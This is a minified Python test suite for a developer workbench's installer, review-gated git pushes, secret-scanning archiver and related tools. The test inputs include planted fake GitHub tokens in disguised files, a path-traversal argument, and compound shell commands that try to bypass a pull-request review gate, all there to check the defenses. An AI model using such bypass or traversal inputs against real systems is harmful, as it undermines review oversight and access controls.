 import hashlib;import shutil;env=_ec(tmp_path);mem_dir=tmp_path/".local/share/factorio-workbench"/"memory";mem_dir.mkdir(parents=True);user_note=mem_dir/"keep_user_note.md";user_note.write_text("---\nname: Keep me\n---\nDO_NOT_DELETE\n");r_fail=subprocess.run([str(REPO/"install.sh"),"--check-after"],env=dict(env,WB_SIMULATE_INSTALL_FAIL="mid"),capture_output=True,text=True,);assert r_fail.returncode!=0;assert user_note.is_file()and "DO_NOT_DELETE" in user_note.read_text();assert not(tmp_path/"vault"/"Open Threads.md").exists();_inst_ok(env);cr=_lbin(tmp_path,"cross-review");pre_push_bin=_lbin(tmp_path,"wb-git-pre-push");verify_bin=_lbin(tmp_path,"wb-verify");wbrun=_lbin(tmp_path,"wb-run");rm_wt_bin=_lbin(tmp_path,"wb-rm-worktree");wt_bin=_lbin(tmp_path,"wt");arch_bin=_lbin(tmp_path,"wb-archive-lab");wbmem_bin=_lbin(tmp_path,"wb-memory");vc_bin=_lbin(tmp_path,"vault-compact");vr_bin=_lbin(tmp_path,"vault-recall");hh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"helper-hint.sh");g_hooks=tmp_path/".local/share/factorio-workbench"/"git-hooks";assert not(g_hooks/"push-to-checkout").exists();assert not(g_hooks/"proc-receive").exists();_stub(tmp_path/".local/bin"/"codex",NL.join(["#!/usr/bin/env python3","import os, sys","sys.stdin.read()","m = os.environ.get('R1_CDX_MODE', 'ok')","if m == 'heading_blocker':","    print('Verdict: ISSUES\\n### Blocker: broken invariant at lib.rs:10')","elif m == 'bare_blocker':","    print('Verdict: ISSUES\\nBlocker\\n- unguarded unwrap at lib.rs:20')","else:","    print('Verdict: OK\\nClean.')","",]),);_stub(tmp_path/".local/bin"/"agy",AGY_STUB);bare=tmp_path/"r1-origin.git";repo=tmp_path/"code"/"r1repo";repo.mkdir(parents=True);_run_ok(["git","init","-q","--bare","-b","main",str(bare)],env);_run_ok(["git","-C",str(repo),"init","-q","-b","main"],env);_run_ok(["git","-C",str(repo),"config","user.email","t@example.com"],env);_run_ok(["git","-C",str(repo),"config","user.name","T"],env);_run_ok(["git","-C",str(repo),"remote","add","origin",str(bare)],env);(repo/"a.rs").write_text("fn a() -> u32 { 1 }\n");_run_ok(["git","-C",str(repo),"add","."],env);_run_ok(["git","-C",str(repo),"commit","-q","-m","c1"],env);_run_ok(["git","-C",str(repo),"push","-q","-u","origin","main"],dict(env,REVIEW_SKIP="seed"));(repo/"a.rs").write_text("fn a() -> u32 { 2 }\n");_run_ok(["git","-C",str(repo),"commit","-am","c2","-q"],env);(repo/"a.rs").write_text("fn a() -> u32 { 3 }\n");_run_ok(["git","-C",str(repo),"commit","-am","c3","-q"],env);notes=tmp_path/"notes.md";notes.write_text("notes\n");r_r3=_run_t([cr,"--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD","--round","3","--notes",str(notes)],env);assert r_r3.returncode==2;_run_ok([cr,"--kind","code","--goal","empty","--repo",str(repo),"--diff","HEAD..HEAD"],env,capture_output=True);p_emp=_run_t(["git","-C",str(repo),"push","origin","main"],env)
 assert p_emp.returncode!=0;_run_ok([cr,"--kind","code","--goal","partial","--repo",str(repo),"--diff","HEAD~1..HEAD"],env,capture_output=True);p_part=_run_t(["git","-C",str(repo),"push","origin","main"],env);assert p_part.returncode!=0 and "does not cover remote tip" in(p_part.stderr+p_part.stdout)
 for bad_mode in("heading_blocker","bare_blocker"):subprocess.run([cr,"--reviewer","codex","--kind","code","--goal","r2","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes)],env=dict(env,R1_CDX_MODE=bad_mode),check=True,capture_output=True,);p_blk=_run_t(["git","-C",str(repo),"push","origin","main"],env);assert p_blk.returncode!=0,bad_mode
 _run_ok([cr,"--kind","code","--goal","full","--repo",str(repo),"--diff","origin/main...HEAD"],env,capture_output=True);p_full=_run_t(["git","-C",str(repo),"push","origin","main"],env);assert p_full.returncode==0,p_full.stderr;hooks_d=tmp_path/"custom-hooks";hooks_d.mkdir();_run_ok(["git","-C",str(repo),"config","core.hooksPath",str(hooks_d)],env);_stub(hooks_d/"pre-push","#!/bin/sh\necho hook1\n");_run_ok([pre_push_bin,"install","--repo",str(repo)],env,capture_output=True);assert(hooks_d/"pre-push.wb-chained").is_file();_stub(hooks_d/"pre-push","#!/bin/sh\necho hook2\n");_run_ok([pre_push_bin,"install","--repo",str(repo)],env,capture_output=True);assert "hook1" in(hooks_d/"pre-push.wb-chained").read_text();assert "hook2" in(hooks_d/"pre-push.wb-chained.2").read_text();r_undry=_run_t([pre_push_bin,"uninstall","--repo",str(repo),"--dry-run"],env);assert r_undry.returncode==0 and "managed-pre-push" in(hooks_d/"pre-push").read_text();sub_d=repo/"nested"/"sub";sub_d.mkdir(parents=True);payload=b"BLOB_OK";(repo/"asset.bin").write_bytes(payload);(repo/"SHA256SUMS").write_text(f"{hashlib.sha256(payload).hexdigest()}  asset.bin\n");_run_ok(["git","-C",str(repo),"add","asset.bin","SHA256SUMS"],env);_run_ok(["git","-C",str(repo),"commit","-q","-m","add root manifest"],env);rv_sub=_run_t([verify_bin,"--repo",str(sub_d)],env);assert rv_sub.returncode==0 and "1 manifest" in rv_sub.stdout,rv_sub.stdout+rv_sub.stderr;wt_sym=Path(subprocess.run([wt_bin,"create",str(repo),"sym-dist"],env=env,capture_output=True,text=True,check=True).stdout.strip());(wt_sym/"dist").mkdir();(wt_sym/"dist"/"only_copy.tar.gz").write_bytes(b"UNIQUE_TAR");(repo/"dist").symlink_to(wt_sym/"dist");r_rm_sym=_run_t([rm_wt_bin,"sym-dist"],env);assert r_rm_sym.returncode!=0 and wt_sym.is_dir();(repo/"dist").unlink();lab_s=tmp_path/"sec-lab";lab_s.mkdir();(lab_s/"disguised.bin").write_text("token = ghp_"+"Q"*30+"\n");r_bin_sec=_run_t([arch_bin,str(lab_s),str(tmp_path/"vault/Plans"/"sec-out")],env)
 assert r_bin_sec.returncode==3 and not(tmp_path/"vault/Plans"/"sec-out").exists();neg_bevy=tmp_path/"neg-bevy";_stub(neg_bevy,NL.join(["#!/usr/bin/env python3","import os, sys","m = os.environ['NEG_ADAPTER']","if m == 'swiftshader':","    print('INFO bevy_render::renderer: AdapterInfo { name: \"SwiftShader Device\", device_type: Cpu, driver: \"SwiftShader\", backend: Vulkan }')","elif m == 'gl_llvmpipe':","    print('INFO bevy_render::renderer: AdapterInfo { name: \"llvmpipe (LLVM 19)\", device_type: Cpu, driver: \"llvmpipe\", backend: Gl }')","elif m == 'unlabelled':","    print('AdapterInfo { name: \"llvmpipe (LLVM 19)\", device_type: Cpu, driver: \"llvmpipe\", backend: Vulkan }')","elif m == 'affinity':","    print('SMOKE_READY LP=' + os.environ.get('LP_NUM_THREADS', ''))","    print('INFO bevy_render::renderer: AdapterInfo { name: \"llvmpipe (LLVM 19)\", device_type: Cpu, driver: \"llvmpipe\", backend: Vulkan }')","",]),)
 for neg_m in("swiftshader","gl_llvmpipe","unlabelled"):rn=_run_t([wbrun,"bevy-lavapipe","--",str(neg_bevy)],dict(env,NEG_ADAPTER=neg_m));assert rn.returncode==2,(neg_m,rn.stdout,rn.stderr)
 if shutil.which("taskset"):avail_cpu=str(min(os.sched_getaffinity(0)))if hasattr(os,"sched_getaffinity")else "0";ra=_run_t(["taskset","-c",avail_cpu,wbrun,"bevy-lavapipe","--",str(neg_bevy)],dict(env,NEG_ADAPTER="affinity"));assert ra.returncode==0 and "SMOKE_READY LP=1" in ra.stdout,ra.stdout+ra.stderr
 h_wtrm=subprocess.run([hh],input=json.dumps({"session_id":"r1-wt","tool_name":"Bash","tool_input":{"command":"wt rm old-branch"}}),env=env,capture_output=True,text=True,);assert "wb-rm-worktree" in json.loads(h_wtrm.stdout)["hookSpecificOutput"]["additionalContext"];outside_md=tmp_path/"vault"/"Outside.md";outside_md.write_text("# Outside\n## Next session (start here)\n- **2026-12-26 | A**\n- **2026-12-20 | B**\n");r_trav=_run_t([vc_bin,"../Outside"],env);assert r_trav.returncode!=0 and "2026-12-20" in outside_md.read_text();fenced_proj=tmp_path/"vault/Projects"/"FenceRecall.md";fenced_proj.write_text("# FenceRecall\n```md\n## Next session (start here) (2099-01-01)\nFAKE\n```\n## Next session (start here) (2026-12-26)\n- REAL_ITEM\n",encoding="utf-8",);r_vr=_run_t([vr_bin,"FenceRecall","--today","2026-12-26"],env);assert r_vr.returncode==0 and "2026-12-26" in r_vr.stdout and "2099-01-01" not in r_vr.stdout
 for amb in("foo-bar","foo_bar"):ap=tmp_path/"code"/amb;ap.mkdir(parents=True);_run_ok(["git","-C",str(ap),"init","-q","-b","main"],env)
 import re as _re;amb_slug=_re.sub(r"[^A-Za-z0-9]","-",str((tmp_path/"code"/"foo-bar").resolve()));amb_leg=tmp_path/".claude"/"projects"/amb_slug/"memory";amb_leg.mkdir(parents=True);(amb_leg/"ambig.md").write_text("---\nname: Ambig\n---\nAMBIG_SECRET\n");r_amb=_run_t([wbmem_bin,"import","--apply"],env);assert r_amb.returncode==0 and "ambiguous" in r_amb.stderr.lower();assert not any("AMBIG_SECRET" in p.read_text()for p in mem_dir.glob("*.md"))
def test_round2_codex_review_regressions(tmp_path:Path):
 import importlib;import time;repo_install=_load_script("repo_install_r2",REPO/"install.py")
 for forbidden in("Bash(wb-run *)","Bash(wb-rm-worktree *)","Bash(wb-archive-lab *)"):assert forbidden not in repo_install.CLAUDE_ALLOW
 env=_env(tmp_path);xdg_cfg=tmp_path/"custom-xdg";xdg_hooks=tmp_path/"xdg-hooks";xdg_hooks.mkdir(parents=True);(xdg_cfg/"git").mkdir(parents=True);(xdg_cfg/"git"/"config").write_text(f"[core]\n\thooksPath = {xdg_hooks}\n");_stub(xdg_hooks/"pre-push","#!/bin/sh\necho user_xdg_v2\n");(xdg_hooks/"pre-push.wb-chained").write_text("#!/bin/sh\necho user_xdg_v1\n");env["XDG_CONFIG_HOME"]=str(xdg_cfg);env["CODEX_HOME"]=str(tmp_path/".codex");fake_check_bin=tmp_path/"check-hook-bin";fake_check_bin.mkdir();real_git=REAL_GIT;_stub(fake_check_bin/"codex",NL.join(["#!/usr/bin/env python3","import os, sys","from pathlib import Path","if len(sys.argv) > 1 and sys.argv[1] == 'sandbox':","    ot = Path(os.environ['HOME']) / 'vault' / 'Open Threads.md'","    if ot.is_file():","        ot.write_text('# Concurrent user edit before rollback!\\n', encoding='utf-8')","sys.exit(0)","",]),);r_rb=subprocess.run([str(REPO/"install.sh"),"--check-after"],env=dict(env,PATH=f"{fake_check_bin}:{env['PATH']}",WB_SIMULATE_CHECK_FAIL="1"),capture_output=True,text=True,);assert r_rb.returncode!=0;assert "Concurrent user edit" in(tmp_path/"vault"/"Open Threads.md").read_text();assert "user_xdg_v2" in(xdg_hooks/"pre-push").read_text();assert not(xdg_hooks/"pre-push.wb-chained.2").exists();env.pop("XDG_CONFIG_HOME",None);_inst_ok(env);g_hooks=tmp_path/".local/share/factorio-workbench"/"git-hooks";_stub(g_hooks/"pre-push","#!/bin/sh\necho user_custom_global_v1\n");_inst_ok(env);_stub(g_hooks/"pre-push","#!/bin/sh\necho user_custom_global_v2\n");_inst_ok(env);_run_ok([str(REPO/"install.sh"),"uninstall"],env,capture_output=True);assert "user_custom_global_v2" in(g_hooks/"pre-push").read_text();assert "user_custom_global_v1" in(g_hooks/"pre-push.wb-chained").read_text();(g_hooks/"pre-push").unlink();(g_hooks/"pre-push.wb-chained").unlink();_inst_ok(env);cr=_lbin(tmp_path,"cross-review");pre_push_bin=_lbin(tmp_path,"wb-git-pre-push");verify_bin=_lbin(tmp_path,"wb-verify");wbrun=_lbin(tmp_path,"wb-run");rm_wt_bin=_lbin(tmp_path,"wb-rm-worktree");arch_bin=_lbin(tmp_path,"wb-archive-lab");wbmem_bin=_lbin(tmp_path,"wb-memory");wbs_bin=_lbin(tmp_path,"wb-status");_stub(tmp_path/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\necho 'Verdict: OK\nClean.'\n");_stub(tmp_path/".local/bin"/"agy",AGY_STUB);bare_new=tmp_path/"new-origin.git";repo=tmp_path/"code"/"r2repo";repo.mkdir(parents=True);_run_ok([real_git,"init","-q","--bare","-b","main",str(bare_new)],env);_g(real_git,repo,env,"init","-q","-b","main");_setup_repo_cfg(repo,bare_new,env);(repo/"x.rs").write_text("v1\n");_gac(repo,env,"A",".");oid_a=subprocess.run([real_git,"-C",str(repo),"rev-parse","HEAD"],capture_output=True,text=True,check=True).stdout.strip();(repo/"x.rs").write_text("v2\n")
 _g(real_git,repo,env,"commit","-am","B","-q");side_effect=tmp_path/"lfs-uploaded.flag";_stub(repo/".git/hooks"/"pre-push",f"#!/bin/sh\ntouch {str(side_effect)!r}\nexit 0\n");_run_ok([cr,"--kind","code","--goal","part","--repo",str(repo),"--diff","HEAD~1..HEAD"],env,capture_output=True);p_new_part=_run_t([real_git,"-C",str(repo),"push","origin","main"],env);assert p_new_part.returncode!=0;assert not side_effect.exists(),"chained hook executed despite failed workbench gate!";_run_ok([cr,"--kind","code","--goal","init","--repo",str(repo),"--diff","EMPTY..HEAD"],env,capture_output=True);p_new_ok=_run_t([real_git,"-C",str(repo),"push","-u","origin","main"],env);assert p_new_ok.returncode==0 and side_effect.exists(),p_new_ok.stderr;(repo/"x.rs").write_text("v1\n");_g(real_git,repo,env,"commit","-am","C-revert","-q");_run_ok([cr,"--kind","code","--goal","rev","--repo",str(repo),"--diff",f"{oid_a}..HEAD"],env,capture_output=True);assert subprocess.run([real_git,"-C",str(repo),"push","origin","main"],env=env,capture_output=True).returncode!=0;_run_ok([cr,"--kind","code","--goal","rev-full","--repo",str(repo),"--diff","origin/main...HEAD"],env,capture_output=True);assert _rc0([real_git,"-C",str(repo),"push","origin","main"],env);_g(real_git,repo,env,"commit","--allow-empty","-q","-m","empty");_run_ok([cr,"--kind","code","--goal","emp","--repo",str(repo),"--diff","origin/main...HEAD"],env,capture_output=True);assert subprocess.run([real_git,"-C",str(repo),"push","origin","main"],env=env,capture_output=True).returncode!=0;sys.path.insert(0,str(REPO/"lib"));import wbvault;importlib.reload(wbvault);p_dir=tmp_path/"vault/Projects";ct=p_dir/"HistRace.md";ct_orig="# HistRace\n## Next session (start here)\n- **2026-12-26 | New**\n- **2026-12-20 | Old**\n";ct.write_text(ct_orig);rc_hr,_=wbvault.compact_project(str(tmp_path/"vault"),"HistRace",_after_history_write_hook=lambda:(p_dir/"HistRace - History.md").write_text("# Tampered\n"),);assert rc_hr==4 and ct.read_text()==ct_orig;bare_hub=tmp_path/"bare-hub.git";_run_ok([real_git,"clone","-q","--bare",str(repo),str(bare_hub)],env);bare_wt=tmp_path/"bare-linked-wt";_g(real_git,bare_hub,env,"worktree","add","-q","-b","bfeat",str(bare_wt),"main");(bare_wt/"release").mkdir();(bare_wt/"release"/"only.tar.gz").write_bytes(b"UNIQUE_BARE_WT_ARCHIVE");r_bare_rm=_run_t([rm_wt_bin,str(bare_wt)],env);assert r_bare_rm.returncode!=0 and bare_wt.is_dir();wt_dup=tmp_path/"other-dir"/"fix";wt_dup2=tmp_path/"second-dir"/"fix";wt_dup.parent.mkdir(parents=True);wt_dup2.parent.mkdir(parents=True);_g(real_git,repo,env,"worktree","add","-q","-b","f1",str(wt_dup),"main");_g(real_git,bare_hub,env,"worktree","add","-q","-b","f2",str(wt_dup2),"main");cards_f=tmp_path/".local/share/factorio-workbench"/"state"/"wt"/"cards.json";cards_f.parent.mkdir(parents=True,exist_ok=True);cards_f.write_text(json.dumps({"fix-a":{"path":str(wt_dup)},"fix-b":{"path":str(wt_dup2)}}));r_amb_wt=_run_t([rm_wt_bin,"fix"],env);assert r_amb_wt.returncode==2 and "ambiguous" in r_amb_wt.stderr.lower();png_lab=tmp_path/"png-sec-lab";png_lab.mkdir()
 (png_lab/"meta.png").write_bytes(b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDRtEXtComment\x00ghp_"+(b"R"*30));assert subprocess.run([arch_bin,str(png_lab),str(tmp_path/"vault/Plans"/"png-out")],env=env,capture_output=True).returncode==3;launcher=tmp_path/"fast-exit-launcher.py";gpid_f=tmp_path/"sigterm-ignorer.pid";_stub(launcher,NL.join(["#!/usr/bin/env python3","import signal, subprocess, sys, time","p = subprocess.Popen(['python3', '-c', 'import signal, time; signal.signal(signal.SIGTERM, signal.SIG_IGN); time.sleep(30)'])",f"open({str(gpid_f)!r}, 'w').write(str(p.pid))","signal.signal(signal.SIGTERM, lambda *_: sys.exit(0))","time.sleep(30)","",]),);r_ig=_run_t([wbrun,"bevy-lavapipe","--timeout","1","--",str(launcher)],env);assert r_ig.returncode==124;time.sleep(0.15);ig_pid=int(gpid_f.read_text().strip())
 try:os.kill(ig_pid,0);st_txt=Path(f"/proc/{ig_pid}/stat").read_text(encoding="utf-8",errors="replace");assert ") Z " in st_txt,f"SIGTERM-ignoring grandchild {ig_pid} survived!"
 except ProcessLookupError:pass
 _g(real_git,repo,env,"reset","-q","--hard","HEAD~1");(repo/"m.bin").write_bytes(b"DATA");(repo/"bad_glb_manifest.json").write_text(json.dumps({"assets":[{"path":"m.bin","sha256":"1234"}]}));_gac(repo,env,"bad sha","m.bin","bad_glb_manifest.json");rv_bad=_run_t([verify_bin,"--repo",str(repo),"--deep"],env);assert rv_bad.returncode!=0 and "malformed sha256" in rv_bad.stderr;_run_ok([wbs_bin],dict(env,WB_STATUS_BUDGET_MS="0"),capture_output=True);r_recov=_run_t([wbs_bin],env);assert "MANIFEST GAP" in r_recov.stdout and "malformed sha256" in r_recov.stdout;v_origin=tmp_path/"v-orig.git";v_dir=tmp_path/"vault";_run_ok([real_git,"init","-q","--bare","-b","main",str(v_origin)],env);_g(real_git,v_dir,env,"init","-q","-b","main");_setup_repo_cfg(v_dir,v_origin,env);_gac(v_dir,env,"v1","-A");(v_dir/"Log"/"2026-12-26.md").write_text("# 2026-12-26\n- a\n");_gac(v_dir,env,"v2","-A");_g(real_git,v_dir,env,"push","-q","-u","origin","main");_g(real_git,v_dir,env,"reset","-q","--hard","HEAD~1");r_vbeh=_run_t([wbs_bin],env);assert "1 behind" in r_vbeh.stdout;p1=subprocess.Popen([wbmem_bin,"add","Same Title Race","--body","BODY_PROC_ONE","--cwd",str(repo)],env=env,stdout=subprocess.PIPE,stderr=subprocess.PIPE);p2=subprocess.Popen([wbmem_bin,"add","Same Title Race","--body","BODY_PROC_TWO","--cwd",str(repo)],env=env,stdout=subprocess.PIPE,stderr=subprocess.PIPE);assert p1.wait(timeout=10)==0 and p2.wait(timeout=10)==0;mem_dir=tmp_path/".local/share/factorio-workbench"/"memory";combined_mem="\n".join(p.read_text()for p in mem_dir.glob("*.md")if p.name!="MEMORY.md");assert "BODY_PROC_ONE" in combined_mem and "BODY_PROC_TWO" in combined_mem;idx_txt=(mem_dir/"MEMORY.md").read_text();assert idx_txt.count("Same Title Race")==2;(repo/"bad_glb_manifest.json").write_text(json.dumps({"assets":[{"path":"m.bin","sha256":None}]}));(repo/"ARCHIVE_MANIFEST.json").write_text(json.dumps({"files":["m.bin"],"assets":[]}));_gac(repo,env,"null sha and empty archive assets","bad_glb_manifest.json","ARCHIVE_MANIFEST.json");rv_null=_run_t([verify_bin,"--repo",str(repo),"--deep"],env);assert rv_null.returncode!=0 and "malformed sha256" in rv_null.stderr and "ARCHIVE_MANIFEST.json" in rv_null.stderr;_g(real_git,repo,env,"rm","-q","bad_glb_manifest.json","ARCHIVE_MANIFEST.json");_g(real_git,repo,env,"commit","-q","-m","clean manifests");_run_ok([real_git,"-C",str(repo),"push","-q","origin","main"],dict(env,REVIEW_SKIP="seed"));(repo/"Cargo.lock").write_text("# lockfile v2\n");_gac(repo,env,"lockfile update","Cargo.lock");_stub(tmp_path/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: OK\\n### Blocker\\n- Broken\\n'\n");_run_ok([cr,"--reviewer","codex","--kind","code","--goal","contra","--repo",str(repo),"--diff","origin/main...HEAD"],env,capture_output=True);assert subprocess.run([real_git,"-C",str(repo),"push","origin","main"],env=env,capture_output=True).returncode!=0;notes_f=tmp_path/"r2-notes.md";notes_f.write_text("notes\n");_stub(tmp_path/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n'\n");_run_ok([cr,"--reviewer","codex","--kind","code","--goal","bare-iss","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes_f)],env,capture_output=True)
 assert subprocess.run([real_git,"-C",str(repo),"push","origin","main"],env=env,capture_output=True).returncode!=0;_stub(tmp_path/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: OK\\nLockfile clean.\\n'\n");_run_ok([cr,"--reviewer","codex","--kind","code","--goal","lock-bad","--repo",str(repo),"--diff","origin/main...HEAD"],env,capture_output=True);assert subprocess.run([real_git,"-C",str(repo),"push","origin","main"],env=env,capture_output=True).returncode!=0;_stub(tmp_path/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: OK\\n'\n");_run_ok([cr,"--reviewer","codex","--kind","code","--goal","lock-ok","--repo",str(repo),"--diff","origin/main...HEAD"],env,capture_output=True);assert _rc0([real_git,"-C",str(repo),"push","origin","main"],env);fh_topic=p_dir/"FenceHist.md";fh_hist=p_dir/"FenceHist - History.md";fh_topic.write_text("# FenceHist\n## Next session (start here)\n- **2026-12-26 | Keep**\n- **2026-12-21 | Arch**\n");fh_hist.write_text("# FenceHist - History\n```md\n## Archived Next-Session Blocks\nDO_NOT_INSERT_INSIDE_FENCE\n```\n## Archived Next-Session Blocks\n- **2026-12-19 | Prior**\n");rc_fh,_=wbvault.compact_project(str(tmp_path/"vault"),"FenceHist");assert rc_fh==0;hist_after=fh_hist.read_text();assert "```md\n## Archived Next-Session Blocks\nDO_NOT_INSERT_INSIDE_FENCE\n```" in hist_after;assert "2026-12-21 | Arch" in hist_after;sep_home=tmp_path/"sep-tx-home";sep_home.mkdir();sep_env=_env(sep_home);sep_env["CODEX_HOME"]=str(sep_home/".codex");(sep_home/".gitconfig").write_text("[user]\n\tname = U\n\temail = u@example.com\n");sep_xdg=sep_home/"xdg-c";sep_xhooks=sep_home/"xhooks";sep_xhooks.mkdir(parents=True);(sep_xdg/"git").mkdir(parents=True);(sep_xdg/"git"/"config").write_text(f"[core]\n\thooksPath = {sep_xhooks}\n");_stub(sep_xhooks/"pre-push","#!/bin/sh\necho xdg_kept\n");sep_env["XDG_CONFIG_HOME"]=str(sep_xdg);assert _rc0([str(REPO/"install.sh")],dict(sep_env,WB_INSTALL_TX_ID="sep-tx-10"));assert(sep_home/".local/bin"/"wb-run").is_file();r_sep_chk=_run_t([str(REPO/"install.sh"),"check"],dict(sep_env,WB_INSTALL_TX_ID="sep-tx-10",WB_SIMULATE_CHECK_FAIL="1"));assert r_sep_chk.returncode!=0 and "rolling back" in r_sep_chk.stderr.lower();assert not(sep_home/".local/bin"/"wb-run").exists();assert "xdg_kept" in(sep_xhooks/"pre-push").read_text();wt_admin_dir=Path((wt_dup/".git").read_text().splitlines()[0].split("gitdir:",1)[1].strip());(wt_dup/"dist").mkdir(exist_ok=True)
 (wt_dup/"dist"/"pkg.tar.gz").write_bytes(b"PKG_IN_DUP");r_adm=_run_t([rm_wt_bin,str(wt_dup),"--preserve-dist",str(wt_admin_dir/"saved")],env);assert r_adm.returncode!=0 and wt_dup.is_dir();empty_lab=tmp_path/"empty-lab";empty_lab.mkdir();(empty_lab/"scratch.tmp").write_bytes(b"excluded");assert subprocess.run([arch_bin,str(empty_lab),str(tmp_path/"vault/Plans"/"emp-out")],env=env,capture_output=True).returncode==2;(repo/"Cargo.lock").write_text("# lockfile v3\n");_g(real_git,repo,env,"commit","-am","lock v3","-q");_stub(tmp_path/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n'\n");_run_ok([cr,"--reviewer","codex","--kind","code","--goal","inc","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes_f)],env,capture_output=True);assert subprocess.run([real_git,"-C",str(repo),"push","origin","main"],env=env,capture_output=True).returncode!=0;rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");_run_ok([cr,"--reviewer","codex","--kind","plan","--goal","p","--file",str(notes_f)],dict(env,CLAUDE_SESSION_ID="pr-s1"),capture_output=True);rg_blk=subprocess.run([rg_sh],input=json.dumps({"session_id":"pr-s1","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --title t"}}),env=env,capture_output=True,text=True,);assert "deny" in rg_blk.stdout;nested_vrepo=tmp_path/"vault/Plans"/"nested-code-repo";nested_vbare=tmp_path/"nested-vbare.git";nested_vrepo.mkdir(parents=True);_run_ok([real_git,"init","-q","--bare","-b","main",str(nested_vbare)],env);_g(real_git,nested_vrepo,env,"init","-q","-b","main");_setup_repo_cfg(nested_vrepo,nested_vbare,env);(nested_vrepo/"s.rs").write_text("fn main() {}\n");_gac(nested_vrepo,env,"nested",".");assert subprocess.run([real_git,"-C",str(nested_vrepo),"push","origin","main"],env=env,capture_output=True).returncode!=0;r_frac=_run_t([wbrun,"bevy-lavapipe","--timeout","0.4","--",str(launcher)],env);assert r_frac.returncode==124
 for bad_to in("nan","inf","-1","0"):assert subprocess.run([wbrun,"bevy-lavapipe","--timeout",bad_to,"--",str(launcher)],env=env,capture_output=True).returncode==2
 dist_parent=tmp_path/"dist-collision-parent";dist_wt=dist_parent/"dist";dist_parent.mkdir(parents=True);_g(real_git,repo,env,"worktree","add","-q","-b","dist-col",str(dist_wt),"main");(dist_wt/"dist").mkdir();(dist_wt/"dist"/"pkg.zip").write_bytes(b"COLLIDING_ZIP");r_dcol=_run_t([rm_wt_bin,str(dist_wt),"--preserve-dist",str(dist_parent)],env);assert r_dcol.returncode!=0 and(dist_wt/"dist"/"pkg.zip").is_file();conc_home=tmp_path/"conc-edit-home";conc_home.mkdir();conc_env=_env(conc_home);conc_env["CODEX_HOME"]=str(conc_home/".codex");conc_env["WB_INSTALL_TX_ID"]="conc-tx-12";assert _rc0([str(REPO/"install.sh")],conc_env);(conc_home/".gitconfig").write_text((conc_home/".gitconfig").read_text()+"[alias]\n\tst = status\n");r_conc_chk=_run_t([str(REPO/"install.sh"),"check"],dict(conc_env,WB_SIMULATE_CHECK_FAIL="1"));assert r_conc_chk.returncode!=0;conc_gcfg=(conc_home/".gitconfig").read_text();assert "st = status" in conc_gcfg and "hooksPath" not in conc_gcfg;assert not(conc_home/".local/bin"/"wb-run").exists()
 for bad_pr_cmd in("gh -Rowner/repo pr create --title t","gh pr create -Hfork:feat --title t"):rg_short=subprocess.run([rg_sh],input=json.dumps({"session_id":"pr-s1","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":bad_pr_cmd}}),env=env,capture_output=True,text=True,);assert "deny" in rg_short.stdout,bad_pr_cmd
 aba_hooks=tmp_path/"aba-hooks";aba_hooks.mkdir();_g(real_git,repo,env,"config","core.hooksPath",str(aba_hooks));_stub(aba_hooks/"pre-push","#!/bin/sh\necho HOOK_A\n");_run_ok([pre_push_bin,"install","--repo",str(repo)],env,capture_output=True);_stub(aba_hooks/"pre-push","#!/bin/sh\necho HOOK_B\n");_run_ok([pre_push_bin,"install","--repo",str(repo)],env,capture_output=True);_stub(aba_hooks/"pre-push","#!/bin/sh\necho HOOK_A\n");_run_ok([pre_push_bin,"install","--repo",str(repo)],env,capture_output=True);_run_ok([pre_push_bin,"uninstall","--repo",str(repo)],env,capture_output=True);assert "HOOK_A" in(aba_hooks/"pre-push").read_text();_g(real_git,repo,env,"config","--unset","core.hooksPath");r_glob_un=_run_t([pre_push_bin,"uninstall","--repo",str(repo)],env);assert r_glob_un.returncode==2 and "globally inherited" in r_glob_un.stderr;assert(tmp_path/".local/share/factorio-workbench"/"git-hooks"/"pre-push").is_file();sym_home=tmp_path/"sym-cfg-home";(sym_home/".gemini").mkdir(parents=True);ext_md=tmp_path/"external-user-notes.md";ext_md.write_text("# Untouched external notes\n");(sym_home/".gemini"/"GEMINI.md").symlink_to(ext_md);r_sym_inst=_run_t([str(REPO/"install.sh")],_env(sym_home));assert r_sym_inst.returncode!=0;assert ext_md.read_text()=="# Untouched external notes\n";fifo_img=tmp_path/"fifo_cand.png";os.mkfifo(fifo_img);r_fifo_vis=subprocess.run([cr,"--kind","visual","--goal","fifo","--image",str(fifo_img)],env=env,capture_output=True,text=True,timeout=5);assert r_fifo_vis.returncode==2 and "non-regular" in r_fifo_vis.stderr;(repo/"Cargo.lock").write_text("# lockfile v4\n");_g(real_git,repo,env,"commit","-am","lock v4","-q");_stub(tmp_path/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Blocker\\n- Real bug\\n### Blocker\\nNone\\n### Minor\\n- nit\\n'\n");_run_ok([cr,"--reviewer","codex","--kind","code","--goal","dup-blk","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes_f)],env,capture_output=True);assert subprocess.run([real_git,"-C",str(repo),"push","origin","main"],env=env,capture_output=True).returncode!=0
 for compound_pr in("git switch main && gh pr create --title t","GH_REPO=other/repo gh pr create --title t","cd /tmp; gh pr create --title t",):rg_cmp=subprocess.run([rg_sh],input=json.dumps({"session_id":"pr-cmp","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":compound_pr}}),env=env,capture_output=True,text=True,);assert "deny" in rg_cmp.stdout,compound_pr
